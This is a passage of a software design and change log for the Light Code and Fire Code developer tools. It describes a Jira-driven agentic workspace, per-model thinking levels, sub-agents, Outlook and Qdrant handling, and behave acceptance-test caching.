  sets it, VS Code does not: **VS Code's webviews cannot use the microphone**; Win+H is the advice there).
- **The Node host's `Permissions-Policy` was `microphone=()`**; it is `microphone=(self)` now (camera and location still
  none). **Fire Code**: the chat iframe's `allow` gains `microphone`, and the window's `with_permission_handler` (wry 0.57)
  allows Microphone so WebView2 does not ask again each time a host's port changes; everything else keeps WebView2's
  handling. **JetBrains' JCEF is unverified** - the button shows the browser's refusal there if it has one.
- Tests: `speech/speech.test.ts`, `ui/speech/recorder.test.ts`, `apps/host/src/speechModel.test.ts` (stand-in audio model
  with no transcription endpoint; tidy; header). **Not verified with a real microphone or a real audio model.**

## 12bn. The agentic workspace: Jira as the agent's work queue (Fire Code 0.122.0, host 0.224.0)

Asked for, Fire Code only: right-click a codebase → enable an agentic workspace; people create Jira issues for the agent;
Fire Code watches the project every N seconds; the codebase's first tab becomes the **master** chat, which assesses each
issue against the codebase's skill before asking permission; approved code work gets a new Bitbucket branch and its own
chat on it, tests first (the tester specialist when configured); support is answered in the master chat; Jira statuses
and comments are kept up to date with the user's permission. Then, mid-build: two skills chosen by **semantic search over
the team's skills** - the project skill and a **final steps** skill (named so, not "deployment": support deploys nothing
and still has a last step); **four kinds of work** (New, Enhancement, Bug fix, Support) each with its own **strategy**,
"New strategy…" from the settings; the start form shows the strategy, defaulted from the settings, with "create a new
one first". Design in `packages/core/src/agentic/workspace.ts`; Rust in `apps/sun/native/src/agentic.rs`.

- **Fire Code keeps the queue; the master chat's host does the network.** Rust: when to look, the board
  (`projects/<id>/agentic.json`, written whole), at most N assessing/asking/working, branch folders (worktrees) and tabs.
  No network in Rust (invariant 2): it asks the master host over the control line it already has (`agentic` requests,
  `agenticAnswer`; host asks `agenticAsk` → `agenticReply` - `controlChannel.ts` `agentic()`). Ops: `context` (the chat's
  part, sent on every host start), `setup` (Jira/Bitbucket sign-in, projects, statuses, fields, strategy library),
  `poll`, `skills` (search), `assess`, `work`. Asks: `asking`, `start`, `report`, `settled`. A chat that takes part gets
  `--eager-session` (its session opens with no page - Fire Code gives it work before anyone looks); the master chat is
  kept awake while the workspace is on.
- **Prerequisites are checked without the network first** (`agentic::check`): Jira and Bitbucket set up in the
  codebase's config, not read-only, a token saved; a git `origin` that parses as Bitbucket (`parse_origin`: https
  `/scm/PROJ/repo.git`, ssh, scp-like) on the same host as the Bitbucket site; never a JupyterHub codebase. Then the host
  signs in to both (`agenticSetup`).
- **The queue** (`agenticPoll`): `buildJql` (project, statuses quoted - custom ones work - whose: me / unassigned / either
  / anyone, extra JQL) through `JiraClient.searchWithField`, the work-type field resolved from its name once
  (`/rest/api/2/field`), `classifyWork` by **exact** values per kind (defaults per kind, the user's list replaces them).
  `Board::merge`: new issues join `new`; one back in a ready status after needs-info/review/done/blocked is assessed
  again; a `new` one no longer ready leaves; declined/cannot/later stay put. Notified once per poll.
- **The assessment is an ordinary master-chat turn** (`startUserTurn`), only when the chat is idle (Rust checks the page's
  state word; the host refuses `busy` and Rust retries in 20 s). The message (`composeAssessMessage`) starts with
  `AGENTIC_PREFIX` and **is never the user's words**: `isAgenticMessage` is excluded from `userText`/`lastUserText`
  beside `isObserverNote`, so an issue's text cannot authorise `http_request`. It names both skills by how they are read
  (`skillRef`: read_file a local one; a team one with search_team_skills by name).
- **Extra master chats** (Fire Code 0.170.0, asked for: "if first chat is busy, it should automatically use next chat to
  get user attention"). `Board::helpers` (chat keys, saved; closed ones dropped). `choose_master` (pure, tested) picks:
  the master if free; else a free helper; a helper starting is waited for, an asleep one started, else `open_helper`
  ("Master N", background, on the board before `start` so it gets `--eager-session`), at most `MAX_HELPERS` (3). A helper
  has the master's part everywhere (`master_role`: context `role: master`, settled/asking/start, host exit), so the host
  side needed nothing. `assessing` is keyed by **chat**, not project (`assessing_chat`, `stop_assessing`); `Pending::Assess`
  carries `chat`; an item's `chat` is the chat holding its form, so Decide now and the notification open that one. The
  page gets `helpers` (shell.js `agenticHelper`: bolt badge, `master helper` class). Not driven in a running window.
- **The start form is the decision** (`agentic_propose_work`, group `always`, `NEVER_AVAILABLE_TO_SCHEDULES`, master chat
  only). Built by the tool from what it **computed** - the live issue, the branch name (`branchNameFor`:
  `bugfix/`/`feature/` + key + slug, `isSafeBranchName`), the base (setting, else Bitbucket's default branch), the Jira
  transition found from the live transitions - never the model's words alone (invariant 8); the model's assessment and
  plan are shown as such. Fields: start / not now / decline, the kind (the user may correct it), the strategy
  (preselected from `strategies[kind]`, "None", "Create a new strategy first…" - only when a specialist exists, since a
  strategy runs through specialists), a note. Asking the approval gate as well would be the same question twice. On
  start: `createBranch` over REST (409 / "already exists" = use it), the transition, then `start` to Fire Code, which
  fetches the branch off the window's thread (`make_branch_folder`: fetch → worktree tracking it; if git cannot fetch,
  the same name from the base, said on the board), opens a chat named `KEY · summary`, and sends it `work` with the work
  order (`composeWorkOrder`: tests first - a failing test for a bug, tests for existing behaviour when there are none -
  the tester, the strategy, the final steps skill, commit/push/PR, report) and the strategy id, which the chat puts in use
  (`useStrategy`) before its first turn. Support: the strategy goes into the master chat and it answers there.
- **Everything else asks**: Jira comments and later status moves are `jira_write_issue` (always asks). `agentic_report`
  (group `always`) only moves the board. "later" (not now / closed form / waiting for a strategy) comes from the form,
  never the model. A turn that ends without a decision leaves the issue `undecided`.
- **UI** (`shell.js`, `agentic.test.ts` drives it): codebase menu → Enable agentic workspace… / Agentic board; the
  master tab is named "Master" with a bolt and its title says what it does; issue chats carry a kind-coloured bar; a pill
  at the right of the tab bar (key, waiting / working / queued, live pulse, red when the last check failed) opens the
  **board** (grouped: waiting for you, in progress, queued, waiting on others, closed; Open chat / Decide now, Assess
  next/again, Skip, Mark done, Remove; Check Jira now, Pause, Settings). The settings window: live checks, project with
  the project's statuses as one-click chips, whose, JQL shown as built, check interval, at most N, the kinds with their
  values and strategy, the two skill pickers (debounced search; local and team hits with owner; Create from template;
  Write it with the agent - prefills the master chat), statuses to move to, base branch. A draft survives going to draw a
  strategy or write a skill (`agenticDrafts`); closing the Strategy window brings the settings back.
- **The Strategy window takes the whole Fire Code window** (asked: "show it in a separate window"): `StrategyEditor`
  dispatches `lc-strategy-window`, the client posts `strategyWindow`, the shell sets `strategy-focus` (sidebar, rail,
  tabs hidden). A true second OS window would need one host to serve two pages of one chat - not done.
- **Setup export** carries the settings (never the board), imported **paused**, a skill path inside the codebase moved
  with it (`follow_folder`).
- Tests: `agentic.rs` (origins, settings, board, folder moves), `packages/core/src/agentic/agentic.test.ts` (JQL,
  kinds, branch names, messages, the form against fake Jira/Bitbucket), `controlChannel.test.ts`,
  `apps/host/src/agenticWorkspace.test.ts` (a running host with stand-in Jira, Bitbucket and model: setup, poll,
  assess, the form with the strategy preselected, the branch POST, the transition, `start`, then the branch chat's
  `work` with the strategy in use), `apps/sun/native/ui/agentic.test.ts`. **Not verified against a live Jira, Bitbucket
  or a running Fire Code window.**

**Unassigned issues that were not picked up** (Fire Code 0.176.0, host 0.269.0; reported for "Mine or unassigned"; the
JQL was right). `Board::merge` revives a `taken` item only after it has **left the queue** (`Item.left_queue`; absent on
older boards counts as left) - reviving it at once would assess it on every poll while Jira's search index is behind.
`searchWithField` pages (`QUEUE_LIMIT` 300, was one read of 50 by priority). `isNobody` / `unassignedAccounts`: an
account called exactly "Unassigned" is nobody, in the JQL, the start form and the claim. `unassignedNote` puts the reason
beside "The query" in the readiness check. **Which of these the reporter hit is not known** - that line is what to ask for.

**Reported again, "picks when it is assigned to me"** (Fire Code 0.186.0, host 0.276.0, Fire Open Code 0.3.62). `heldByOthersJql` +
`isNobody` now find a placeholder account by reading the queue's other assignees (an inactive account, or a token without user
search, defeated the lookup by name). `agenticPoll` answers `unassigned: { text, statuses }` when none is queued (five minutes
between looks); the board shows it with "Watch X too". Still the likeliest cause: a workflow that changes status on assignment.

**A report of completed work** (Fire Code 0.180.0, host 0.270.0, Fire Open Code 0.3.56; asked for: a date range, last week by default;
Jira ID, description summarised by the agent, requestor, when completed; "copiable and exportable to excel").
`Board::completed` (5000, `note_completed` at **every** place a phase becomes done - merge, `report`, Mark done - so a new one
must call it; `adopt_completed` takes in older boards' done cards) is the record: cards are pruned, removed and reopened.
The rows go to the window at once from Rust; the master host's `doneReport` op (`agentic/doneReport.ts`) fills in the reporter
and a description, eight issues per model call, no tools, issue text as data, cached per exact text; a failure keeps the
Jira titles. 300 issues a report. `shell.js` writes the .xlsx itself (`agZip`, stored zip; inline strings, never formulas;
`saveFile` through Rust's dialog); clipboard cells carry `mso-number-format:'\@'` for the same reason. Opened in real Excel.
**More issues by JQL** (Fire Code 0.188.0, host 0.278.0, Fire Open Code 0.3.64; asked for): master-host op `reportSearch` (`searchForReport`) runs
first, `add_found` merges by key (the board's time wins; board rows present = newest first, JQL alone = Jira's order), then
`doneReport` describes the rows as before. The JQL runs as typed; only the starter buttons use the dates. Read only, never queued.

## 12bo. Thinking levels per model (VS Code 0.247.0, host 0.224.0, Fire Code 0.122.0)

Asked for: "the vertical slider should show more options to increase the effort ... study qwen, glm and gemini ... show
slider according to how the model name starts with", and "for unknown models you can still keep on or off". Supersedes
§12bk's step rule (its per-model storage is unchanged). `providers/thinkingControl.ts` `thinkingStepsFor` - from each
family's documentation, checked December 2026 (Google's thinking page and OpenAI-compatibility table, Z.ai's thinking
docs, Qwen's model cards and vLLM's reasoning docs):
- `ThinkingLevel` is now `off | minimal | low | medium | high | xhigh | max` (config enums, protocol, UI).
- **gemini** (name starts with it): 2.5 Flash off–high, 2.5 Pro low–high (budget); 3 and later always think - 3 Pro
  low/high, 3.1 Pro low/medium/high, Flash and Flash-Lite minimal–high (3.8 Flash without minimal), 4 low/medium/high and
  xhigh on Neon/Hydrogen. OpenAI wire: `reasoning_effort` (off → `none`, 2.5 only); native: `thinkingLevel` for 3+,
  `thinkingBudget` for 2.5.
- **glm**: <4.5 none; 4.5–5.1 off/on (`enable_thinking`); 5.2 off/high/max (`enable_thinking` + `reasoning_effort`);
  5.3+ low/high/max, `reasoning_effort` only - Z.ai refuses switching them off and any other effort value.
- **qwen**/**qwq**: hybrid 3/3.5/3.6 off/low/medium/high - low/medium add vLLM's `thinking_token_budget` (2048/8192), high
  is uncapped (what "On" meant, so a saved High is unchanged); 2507-Thinking and QwQ low/medium/high (budget only);
  Instruct-2507 and Coder none.
- Claude and OpenAI reasoning: off–high. Kimi, Gemma 4: off/on. **Unknown: off/on** (was hidden) - on sends
  `enable_thinking` and `reasoning_effort`, off `enable_thinking: false`; only once the slider is moved.
- `clampThinking`: a level a model lacks is sent as its nearest step, upward on a tie (applied in `applyThinking`).
  So suggestions while typing, which ask for thinking off, get Gemini 3+'s lowest level instead of `thinkingBudget: 0`
  (which the always-thinking models refuse) - this changes §12bf's Gemini note.
- **A server that names a thinking field in its refusal** (an older vLLM's reasoning_effort literal, a server without
  thinking_token_budget) is asked again without it, remembered per base URL and model (`NO_THINKING_FIELD`,
  providers/openai.ts); the error body is read once per response (`readError`) and shared by every fallback.
- The capabilities message carries `thinkingSteps`; the slider (`ThinkingSlider`, prop `steps`) names them (Minimal,
  Extra high, Max; On/Off for a plain switch). The per-model correction still wins (levels = the family's own).
- Tests: `thinkingControl.test.ts` (steps per family), `openModels.test.ts` (request bodies, the refusal fallback, Gemini
  native), `ThinkingSlider.test.tsx`, host `profileModel.test.ts`. **Not verified against a live Gemini, GLM or Qwen server.**

## 12bp. Talks between issue chats, a checked Turn On, git's sign-in, fuzzy thinking, sub-agents (VS Code 0.248.0, host 0.225.0, Fire Code 0.123.0, JetBrains 0.4.77)

Asked for together, from real use of §12bn and §12bo.

- **One list of agentic request ops**, in core (`AGENTIC_REQUEST_OPS`, `isAgenticRequestOp`); the host's control line
  checks it. The host kept its own list, which lacked `skills`, so the settings window's skill search failed with
  '"skills" is not something this host answers'. `controlChannel.test.ts` sends every op in the list.
- **Issue chats settle shared files** (asked: "discuss about the conflicts if they are going to touch the same file ...
  make this process efficient"). `agentic_coordinate` (item chats only, group `always`): `claim` the files and the
  one-line change before the first edit; Fire Code (`Board.claim`, `overlaps`) answers with every other item that
  claimed or (from git) changed one; the claimer `propose`s terms in one call, the other `accept`s. `MAX_ROUNDS` 3
  proposals or `MAX_MESSAGES` 10 and the talk is stuck: the board's "Shared files" section decides ("KEY first" or free
  terms). Unclaimed overlaps found in git are told only to the later-started chat, once per file. Messages go through
  the `message` op: an idle chat starts a turn, a busy one gets it at its next step through the loop's
  `drainAgentMessages` (which, like observer notes, never resets the step budget). `AGENT_MESSAGE_PREFIX`;
  `isAgenticMessage` keeps them out of user text, compaction's kept words and handoff facts. Waiting for another item
  (`waiting`, released on its merge) and `taken` (another workspace got it) are outcomes; a PR with conflicts shows on
  its card with "Ask its chat to resolve".
- **Turn On only after `verifyAgenticSetup`** (the `verify` op, run by the master host): Jira sign-in, project, every
  status and move, the kind field, the JQL, Bitbucket sign-in and the base branch, both skills, strategies (and a
  specialist), and the master chat's model (`testConnection`). Rust keeps the verified cleaned settings and **refuses
  to save anything else**; the window's Turn On waits for `readyNow()`.
- **Searchable pick lists** (`searchPick` in shell.js) for project, statuses, kind field and values, moves, and the base
  branch, listed by `git branch -a` in the codebase folder (`agenticBranches`). At most 20 at once (was 5).
- **Bitbucket HTTP access tokens**: `currentUser` falls back from the whoami servlet (empty for project/repo tokens) to
  `X-AUSERNAME` on `/rest/api/1.0/projects?limit=1`. **`bitbucket.useGitCredentials`**
  (`platform/node/gitCredential.ts`): `git -c credential.interactive=false credential fill` with
  `GIT_TERMINAL_PROMPT=0`/`GCM_INTERACTIVE=never` for the site, read only (never `approve`/`reject`), five minutes in
  memory, sent as Basic to that site only; forgotten on save and before a test.
- **Fuzzy model identity** (`providers/families.ts` `modelIdentity`): the earliest family token at a word boundary wins
  (gemini, chatglm/glm, qwq/qwen, kimi/moonshot - not `moonshotai/`, the publisher - gemma, claude, deepseek, openai);
  the version tolerates `-`, `_`, `.` and `p`, never reads a size (`-32b`). Versionless GLM/Kimi offer Off/Low/High/Max
  and send both the switch and the effort. **Kimi** (Moonshot's docs, vLLM#43728): K2.x Off/On as
  `chat_template_kwargs {thinking, enable_thinking}`; K3+ Low/High/Max `reasoning_effort`; K2-Thinking nothing.
- **Sub-agents** (`agents/subAgents.ts`, asked for: the main agent creating sub-agents, assigning models itself, using
  its own, or following the Agents tab's roles; then "available ... at any point of time ... even under a chat" - on unless
  `enabled` is false, in any chat and mode). Config `subAgents` (enabled, `models`: choose/main/roles, `profiles`,
  `maxAtOnce` 4 up to 8, `canWrite` on unless false, `maxSteps` 30), user-scope only, shared under Agents. A sub-agent
  is a `ResolvedAgent` made on the spot (`subAgent: true`, `maxSteps`, role `sub-<name>`) and consulted through
  **`consultAgentNow`** - the specialist path: its own Rust process per name for the chat, reads free, every other tool
  through `approveForAgent` with its label as `requestedBy`. With write it gets write_to_file, apply_diff and, when the
  mode has `command`, execute_command; Ask mode gives it nothing that writes. The model is looked up in
  `subAgentChoices` built from config (chat model, available role seats, allowed providers' models incl. their
  `modelOverrides`/`modelThinking` keys), so a model the setting does not allow cannot be named into use; under `choose`,
  `provider/model` on an allowed provider is accepted. `describeSubAgents` is a prompt section (fixed per settings);
  the tool's description is short because that section carries the rules. `run_subagents` is in
  `NEVER_AVAILABLE_TO_SCHEDULES`. Settings → Agents → Sub-agents (`SubAgentsSection.tsx`). **Not verified against a
  live model.**
- Tests: `agentic.rs` (talks, git notices, waiting), `agentic.test.ts` (core), `gitCredential.test.ts`,
  `atlassian.test.ts` (the token fallback), `thinkingControl.test.ts`/`openModels.test.ts` (fuzzy names, Kimi),
  `subAgents.test.ts`, `SubAgentsSection.test.tsx`, `apps/sun/native/ui/agentic.test.ts` (dropdowns, readiness, talks).

## 12bq. Outlook from many chats, and choices remembered per model (same releases as §12bp)

- **Outlook takes turns** (reported: Outlook connectivity poor from Fire Code, folders not detected, "maybe many chat
  sessions"). Every Fire Code chat and VS Code window has its own PowerShell Outlook helper and they called Outlook at
  once; it refused them as busy and the 8-deep folder walk timed out. `office/outlookTurn.ts`: `withOutlookTurn` - a
  `wx` lock file `outlook-turn.lock` in `<personalDir ?? codebaseDir ?? storageDir>/outlook` (pid, time, op), taken over
  when its process is gone or older than the request limit + 30 s; `OfficeBridge.request` wraps every `outlook.*` op
  (`turnDir`), waiting up to twice the limit and then saying another chat is using Outlook. Excel is not wrapped.
- **One folder tree per user**: `outlook-folders.json` moved to that shared folder (a chat's old cache copied over
  once); the mail sync's `expandSubfolders` uses it when under a day old and depth 8, walking (and sharing) only otherwise.
- **One mail index per codebase**: `MailStore(services.codebaseDir ?? storageDir)` (old index copied over once,
  `adoptMailIndex`), and `runMailSync` takes `mail-sync.lease` (`wx`, taken over when its pid is gone or after 3 h); a
  chat that finds it held skips that sync. Every chat's timer still fires; only one works.
- **Images and Thinking remembered per provider and model** (asked: "remember it ... at provider + selected model
  level"). `providers/modelChoices.ts`: `<personalDir ?? storageDir>/model-choices.json`, keyed by the normalised base
  URL and the model (not the profile id - copied configs differ), `null` meaning set back to the default. Written by
  `setModelImages`, `setModelThinking` and a Providers form save; applied by `applyModelChoice` on `setProfileModel` and
  in `postCapabilities` (`restoreModelChoice`, saving only on a difference). Why a file of its own when the profile keeps
  both per model: within one host that held, but a Fire Code codebase with its own config never saw a choice made in
  another, and an older window drops nested profile fields when it saves. The latest choice wins everywhere, so a hand
  edit of those two fields is overridden once the model has a remembered choice. `withProfileModel` no longer files a
  carried-over thinking level as the departing model's own.
- Tests: `outlookTurn.test.ts`, `modelChoices.test.ts`, host `profileModel.test.ts` (two configs, one personal folder).
  **Not verified against a live Outlook with several chats.**

## 12br. Qdrant carried by Fire Code, tokens per Jira issue, agentic pre-approval (VS Code 0.249.0, host 0.226.0, Fire Code 0.124.0, fire-fs 1.6.0, JetBrains 0.4.78)

Asked for together.

- **Fire Code bundles qdrant.exe** ("light code can get it from fire code when it is installed, in that way only fire code
  will have a big installer"). `scripts/fetch-qdrant.mjs` (build step, version and archive SHA-256 pinned, LICENSE beside
  it, cached in `.qdrant-cache/`) → `apps/sun/scripts/build.mjs` copies to `dist/qdrant/`; the smoke test checks both
  files. Fire Code passes `--qdrant` to every host (`system::bundled_qdrant`) and records it in `helper.json`;
  `findFireCodeQdrant` (`platform/node/fireHelper.ts`) finds it from VS Code and the plain Node host (never `--server`).
- **`LocalQdrant`** (`platform/node/localQdrant.ts`): **one per Windows user**, state in `%LOCALAPPDATA%\light-code\qdrant`
  (run.json, key, start.lock, last-used, log). Whoever needs it first starts it (the user's choice), under a `wx` start
  lock; 127.0.0.1 only, free ports (the previous ones preferred), an API key it generated (no key, 401), telemetry off
  (invariant 4), static content off, inherited `QDRANT__*` variables stripped, detached. A changed storage folder
  (`localQdrant.storageDir`) restarts it on the next `ensure()`; stopped after `localQdrant.idleMinutes` unused. A Qdrant
  started by a Fire Code chat dies with that codebase's job object; the next `ensure()` starts it again on the same
  folder. Its health check goes through the one HttpClient (invariant 2). `localQdrant` is user-scope only and
  `NEVER_SHARED`. A search connection with `local: true` gets its address and key from `ensure()` at use
  (`vectorStoreConnectionFor`); nothing is contacted until the user adds it (invariant 3). Settings → Search → Local
  Qdrant (`LocalQdrantSection.tsx`): folder with Browse, idle time, Add as a search connection, Use it for mail indexing
  (`retrieval.stores.mail`), Start/Stop. `localQdrant.test.ts` runs the real exe from the cache.
- **Tokens per Jira issue** (`agentic/workUsage.ts`). The user's choices: a **number** field for the total, a **text**
  field for the per-model/agent JSON - or, when the project has an OpenSearch connection, the full record in
  `light-code-work-<project>` (create-only documents, `dynamic: false`, `payload`) and `opensearch:<index>/<id>` in the text
  field - **asked with the done report**. Jira has no JSON field type. Counted where it ran: the main loop's `onUsage`,
  `runConsultation`'s new `onUsage` (in-process specialists and sub-agents), and the Rust role process's `spent` on each
  answer (`role_agent.rs`: provider counts, else estimated). All of them also feed the usage dashboard's `recordTokens`
  (Rust specialists were not counted there before). Attributed to `currentWorkKey()`: an item chat's issue, or the support
  issue the master chat is answering (`workStarted` from the start form, cleared at its done report). Kept per chat in
  `<storageDir>/agentic-usage.json`, so a restart keeps counting; cleared once written. `agentic_report` with `done` asks
  through `requestForm` with the literal values (invariant 8); declining writes nothing. `AgenticConfig.tokenField` /
  `tokenDetailField` (Rust `token_field` / `token_detail_field`); `JiraClient.fields()` now returns the schema type, and
  the setup lists `numberFields` / `textFields` (text = textfield/textarea custom types); `tokenFieldId` refuses a field
  of the wrong kind, and Turn On checks both. `workUsage.test.ts`; `agentic.test.ts` (UI) for the pickers.
- **Agentic pre-approval** ("it doesn't have to wait for approval to create or update plan ... open an outlook email so
  that it can wait for user to click send"). `PolicyApprovalGate`'s fifth argument `getPreApproved`, checked first;
  `AGENTIC_PRE_APPROVED` = update_plan, plan_progress, outlook_create_draft, open_email, only while the chat has an
  agentic part. The user's yes on the start form is the approval; the draft still waits for Send (§12k).
  `preApproved.test.ts`.
- **Not verified against a live Jira or OpenSearch** for the token record; the bundled Qdrant is verified by running it.

### A page about Light Code and Fire Code (VS Code 0.250.0, host 0.227.0, Fire Code 0.125.0)

Asked for: one page describing every feature of both products that the assistant uses whenever it is asked for a
Confluence page about them, "attractive and simple", not throwing too much at the reader, onboarding customised from the
existing setup or the internal wiki, highlighting what OpenCode and Roo Code do not cover.

- **One copy of the content**, `overview/featurePage.ts` (pitch, two products, six highlights, `ONLY_HERE`, eight
  `GROUPS`), rendered as Confluence storage (`featurePageStorage`: everything inside one `ac:layout` - panels, two- and
  three-column sections, status lozenges for Fire-Code-only items, one `expand` per area) and as Markdown for the help
  topic `product-overview`. **Update it with every feature**, as the handbook. `featurePage.test.ts` checks the XHTML is
  well-formed, that values are escaped, and that every topic an item names exists.
- **Two pages** (the user's correction: "2 page templates, one for light code and other for fire code"):
  `confluence_write_page` takes `template: "light-code-overview" | "fire-code-overview"` instead of a body, with
  **flat** siblings `includeMySetup`, `notes`, `sources` ("Title | URL"), `contact`, `onboarding` - flat because several
  models send a nested object as JSON text. Built host-side so the approval diff is the exact page (invariant 8). The
  Light Code page leaves out Fire-Code-only items; the Fire Code page has them and Fire Code's install. Every macro
  carries `ac:schema-version="1"` and characters XML forbids are stripped (`xmlSafe`), so pasted wiki text cannot make
  Confluence refuse the page.
  `includeMySetup` lists the providers' label, address, model, format and *kind* of sign-in plus connection names
  (`overviewSetupSummary` in the bridge) - never a key or secret reference. Notes are Markdown the agent condenses from
  wiki pages it read with `confluence_read_page`, rendered in an "In our organisation" panel.
- **The comparison claims only what holds for both as shipped** (OpenCode has MCP, LSP, subagents, skills, plugins and
  a desktop app; Roo Code had indexing, modes, checkpoints, a browser) and the page says either may reach some of it
  through MCP or plugins. Re-check before adding a row.
- **Agentic settings status lists** (Fire Code): `statusesFor` offers the project's statuses, else every Jira status
  (`JiraClient.allStatuses`, `/rest/api/2/status`) with the reason - so a new form with no project chosen is not empty;
  verify uses the same list; the move pickers are redrawn when Jira answers.

## 12bs. Acceptance tests per chat, and master kept current (Fire Code 0.126.0)

Asked for: a view of a branch's Gherkin features and their acceptance results - every feature, its scenarios with
results, which scenario broke, the plain feature file with Gherkin highlighting, a Run per feature, a collapsible
scenario view with a status at feature, scenario and step - per branch chat, with a cache so that only main runs
everything and branches re-run only features whose related code changed. The user's choices: **behave**; **coverage +
step matching**; **mark, I click Run** (no automatic runs, no agent tool). Fire Code only: `apps/sun/native/src/
acceptance.rs` (engine), `acceptance_app.rs` (window, runs, events), `gherkin.rs`, `ui/acceptance.{html,css,js}`.

- **A result belongs to the code it ran against, not to a branch or commit.** Each run records the feature's footprint
  with a content hash per file (CRLF ignored): the feature file, the step files its steps match (behave's `parse`
  and `re` matchers, read statically) and their import closure, `environment.py`, behave's config files, settings'
  shared globs, and - with coverage - the files the feature **executed beyond what loading the steps executes**.
  `standing()` reuses any stored result whose files all hash the same here, so main's full run serves every branch, a
  branch re-runs only what its edits touched (uncommitted included), and identical code shares results. A file newly
  depended on (a new matching step file) also makes a result stale. Stored per codebase, shared by its chats:
  `<codebase dir>/acceptance/results.json` (16 records per feature, the newest main one always kept) and `logs/`.
- **The baseline subtraction is load-bearing** (found by the real run): behave imports every step module for every
  feature, so their imports' top level runs whatever the feature, and plain coverage tied every feature to every
  shared module. A `behave --dry-run` under coverage per steps folder per run gives what loading executes;
  `beyond_loading` keeps only files with lines run beyond it, then their import closure is added (a module-level
  constant they use runs only at import).
- **A single-scenario run reports every other scenario as skipped** (behave 1.3): those are dropped, not stored over
  real results; the run is merged into the whole result of the same fingerprint. behave 1.3 also lists Background
  steps inside each scenario without marking them; matched by line to the background element.
- Runs: one process per feature (`parallel`, default 1), cwd the chat's folder, Fire Code's environment, inside a
  `host::Job` (Stop and the time limit end the tree), our own coveragerc so a project's cannot redirect data. Python:
  setting, else `.venv`/`venv` in the chat folder, else Light Code's `python.venvPath` (`configured_venv`: the
  codebase's `workspaces` entry first, relative = the codebase's folder), else the main checkout's `.venv`/`venv`
  (worktrees have none), else `python`; probed for behave and coverage without importing either (the probe also
  returns `sys.executable`). The settings sheet lists `python_candidates` - those, `py -0p`, PATH - each probed in
  parallel (`pythons`), and Browse is an rfd dialog over the window (`browsePython`, handled in main.rs's event loop,
  which holds the window). Fire Code 0.127.0. Hub codebases are refused (code is not here).
- **Ask the agent** (branch chats): puts the files changed since the merge-base with origin/<default> plus untracked,
  and every feature's status, in the chat's message box (`prefillChat` with `select`) - for what coverage cannot see
  (config, SQL, templates, data). The agent proposes; the user runs.
- Tab bar pill (`acceptancePill`, asked for on first show of a chat, `acceptanceSummary`), chat menu item, setup
  export carries settings (a Python path missing on the new machine is cleared), never results.
- `real_behave_end_to_end` (ignored; `LC_ACC_PYTHON`, `LC_ACC_REPO`) drives real behave 1.3.3 + coverage 7.18 on a
  git repo with a worktree: main runs all, a branch reuses, a run-time-only import is mapped, an unrelated shared
  change does not stale another feature, a failure is read to the step and message, a scenario run merges.
  **Not verified in a running Fire Code window** - the window was checked in jsdom and headless Edge screenshots.

**Bulk runs, resuming, and the agent fixing tests** (Fire Code 0.148.0; asked: 118 features take too long; after a
restart run only what is left; tests failing for a technical reason fixed by the codebase's agent, "not the actual
code"). The time is Python's, so Rust schedules rather than replaces: `schedule` starts the longest first (last
duration; unknown first) and `@serial` features last and alone (`Gate` + Condvar); "At once" sits in the header;
`COVERAGE_CORE=sysmon` on Python 3.12+ (coverage < 7.4 ignores it). Results were already saved per feature, so **Run
what's left** is notRun + stale; `plan-<chat>.json` (written at a run's start, removed when it ends either way) gives
**Finish it** for a run Fire Code never saw end. `technical_reason`: behave not starting, HOOK-ERROR, an undefined step,
or an error naming ModuleNotFoundError/ImportError/SyntaxError/NameError/AmbiguousStep...; never an AssertionError,
a timeout or a stop. **behave 1.3 puts a non-assertion exception only in the text output** (status "error", no
error_message in the JSON) - found by `real_behave_technical_failures_and_parallel_runs`, so the log is read too. The
fix goes to the window's own chat over the existing `agentTask`/`agentDone` line (`origin: 'acceptance'` frames the
message; ids `acc-*` are routed to `acceptance_fix_done` before codebase agents), sent only when the chat is idle (the
host's "busy" refusal waits again), the chat started with an eager session if asleep; its edits go through the chat's
approvals as usual. Before and after, `dirty_files` hashes git's changed files, and anything not `is_test_file` is named
in the window. Then the features run again, up to `fixAttempts` (2).

**Agentic: master kept up to date** (asked: "agent should make sure master is up to date ... regular fetch").
`agentic::sync_master`: `fetch --prune origin` on the poll's rhythm (at most every 2 minutes), then `merge
--ff-only origin/<base>` only when the codebase folder is on the base branch, has no commits of its own, no
uncommitted tracked changes, and the master chat is idle and assessing nothing. Never a merge commit, reset or stash;
the board's `.ag-master` line says what happened or why not. Tested against a real remote and clone.

## 12bt. Agentic fixes and shared setups, acceptance grouping, sub-agents on screen, read-only skills (VS Code 0.252.0, host 0.229.0, Fire Code 0.129.0)

Reported and asked for together.

- **The agentic board could not be closed, and opened blank.** `.ag-board { display: flex }` beat the `hidden`
  attribute, so `closeAgenticBoard` did nothing and a board closed for lack of config stayed as an empty panel.
  `.ag-board[hidden] { display: none }`; a board opened before Fire Code sends it says "Loading the board" with Close.
- **"null" / "nullnull" beside +**: `replaceChildren(..., null)` writes the word. `shell.js` now patches `append`,
  `prepend` and `replaceChildren` on Element and DocumentFragment to skip null/undefined/false - for the whole page,
  not per call. `acceptance.js`'s `el()` had no `html` option, so its row Run icons were empty; added.
- **Agentic settings**: `projectSkillExtra` / `finalSkillExtra` (Rust `Config`, core `AgenticConfig`; capped 8000) go
  into the assessment, the work order and `agenticGuidance` (every turn) through `extraInstructions`. The kind-of-work
  field and values are gone from the window (asked: the agent reasons the kind); the window drops saved ones on open;
  the assessment says Jira's type "suggests" a kind. A strategy per kind stays.
- **Agentic chats' own choices** (`agentic-chat-choices.json` in the chat's storage dir): an issue chat runs Auto
  (`modeIdHere`), any agentic chat hands off (`autoHandoffHere`, compaction off unless chosen) unless changed in that
  chat; `setMode`/`setAutoHandoff`/`setAutoCompact` there change only the chat. Settings are posted when the agentic
  context arrives. `set_strategy_contracts` joined `AGENTIC_PRE_APPROVED`.
- **Shared, named setups** (`agentic/sharedSetups.ts`, op `shared` list/save/remove, Rust `Pending::Shared`,
  `agenticShared`): `Config.name`; one OpenSearch index `light-code-agentic-setups` on the codebase's OpenSearch
  connection, one document per name (replaced on save, "replaced the one X saved"). Stored: the window's settings
  without `enabled`; a skill inside the codebase by relative path (`forSharing`), resolved in the loader's checkout
  (`forThisCodebase`; a path climbing out is dropped); a skill elsewhere by name. Choosing one fills the window
  (`openAgenticSettings(project, carried)`); the readiness check and Turn on still run here. No credentials exist in
  the window to share.
- **Acceptance tests**: `gherkin::Feature.category` from a header `# category:` comment or `@category:`/`@category=`
  tag (`category_path`, " / " levels); `Settings.groups` (path -> group, levels) with `setGroup`; `forget`/`forgetAll`
